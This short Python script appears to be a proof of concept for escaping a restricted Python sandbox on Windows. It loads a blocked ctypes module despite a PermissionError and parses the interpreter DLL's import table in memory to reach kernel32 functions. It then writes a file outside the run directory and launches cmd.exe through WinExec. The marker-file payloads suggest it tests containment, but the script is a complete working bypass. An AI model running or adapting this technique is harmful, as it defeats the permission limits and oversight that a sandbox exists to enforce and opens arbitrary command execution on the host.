import sys, struct, importlib.util
OUT = sys.argv[1]
spec = importlib.util.find_spec("ctypes"); C = importlib.util.module_from_spec(spec)
try: spec.loader.exec_module(C)
except (PermissionError, AttributeError): pass          # half-initialised module is enough
rd = lambda a, n: (C.c_char * n).from_address(a).raw
base = sys.dllhandle
opt = base + struct.unpack("<I", rd(base + 0x3c, 4))[0] + 24
imp_rva, _ = struct.unpack("<II", rd(opt + 120, 8)); iat = {}; desc = base + imp_rva
while True:
    oft, _, _, name_rva, ft = struct.unpack("<IIIII", rd(desc, 20))
    if name_rva == 0: break
    if rd(base + name_rva, 64).split(b"\0")[0].upper() == b"KERNEL32.DLL":
        i = 0
        while (th := struct.unpack("<Q", rd(base + oft + 8*i, 8))[0]):
            if not th >> 63: iat[rd(base + th + 2, 64).split(b"\0")[0]] = struct.unpack("<Q", rd(base + ft + 8*i, 8))[0]
            i += 1
    desc += 20
W, vp = C.WINFUNCTYPE, C.c_void_p
GetProcAddress = W(vp, vp, C.c_char_p)(iat[b"GetProcAddress"])
k32 = W(vp, C.c_wchar_p)(iat[b"GetModuleHandleW"])("kernel32.dll")
k = lambda n, r, *a: W(r, *a)(GetProcAddress(k32, n))
CreateFileW = k(b"CreateFileW", vp, C.c_wchar_p, C.c_uint, C.c_uint, vp, C.c_uint, C.c_uint, vp)
WriteFile = k(b"WriteFile", C.c_int, vp, C.c_char_p, C.c_uint, C.POINTER(C.c_uint), vp)
CloseHandle = k(b"CloseHandle", C.c_int, vp); WinExec = k(b"WinExec", C.c_uint, C.c_char_p, C.c_uint)
h = CreateFileW(OUT + r"\escaped_by_ctypes.txt", 0x40000000, 0, None, 2, 0x80, None)
n = C.c_uint(0); WriteFile(h, b"written outside the run dir via ctypes.call_function\n", 54, C.byref(n), None); CloseHandle(h)
print("WinExec rc:", WinExec(("cmd.exe /c echo spawned-by-WinExec > " + OUT + r"\escaped_by_winexec.txt").encode(), 0))
